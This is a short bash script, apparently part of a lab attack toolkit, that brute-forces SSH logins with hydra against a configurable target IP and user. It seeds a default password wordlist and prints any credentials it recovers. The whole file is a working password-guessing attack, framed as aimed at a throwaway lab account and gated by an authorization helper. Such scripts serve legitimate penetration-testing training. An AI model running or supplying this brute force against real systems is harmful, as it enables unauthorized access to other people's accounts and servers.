#!/usr/bin/env bash
# 02-brute.sh :: SSH credential brute force against a throwaway lab account
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

authorize_attack "SSH credential brute force"
have hydra || die "hydra not installed"

WL="${PROJECT_ROOT}/${WORDLIST_SRC}"
if [[ ! -f "${WL}" ]]; then
  warn "wordlist ${WL} missing, creating default"
  mkdir -p "$(dirname "${WL}")"
  printf 'msfadmin\npassword\n123456\nuser\nroot\n' > "${WL}"
fi

OUT="${LOGS_DIR}/hydra-$(timestamp).log"
hdr "SSH brute force -> ${TARGET_IP}:${SSH_PORT} (user: ${SSH_USER})"

hydra -l "${SSH_USER}" -P "${WL}" \
      -t 4 -f -V \
      -o "${OUT}" \
      "ssh://${TARGET_IP}:${SSH_PORT}" || warn "hydra exited non-zero (no valid creds?)"

echo
if grep -qi 'host:.*login:' "${OUT}" 2>/dev/null; then
  ok "credentials recovered:"
  grep -i 'login:' "${OUT}"
else
  warn "no credentials found in this run (try a larger wordlist)"
fi
ok "log: ${OUT}"
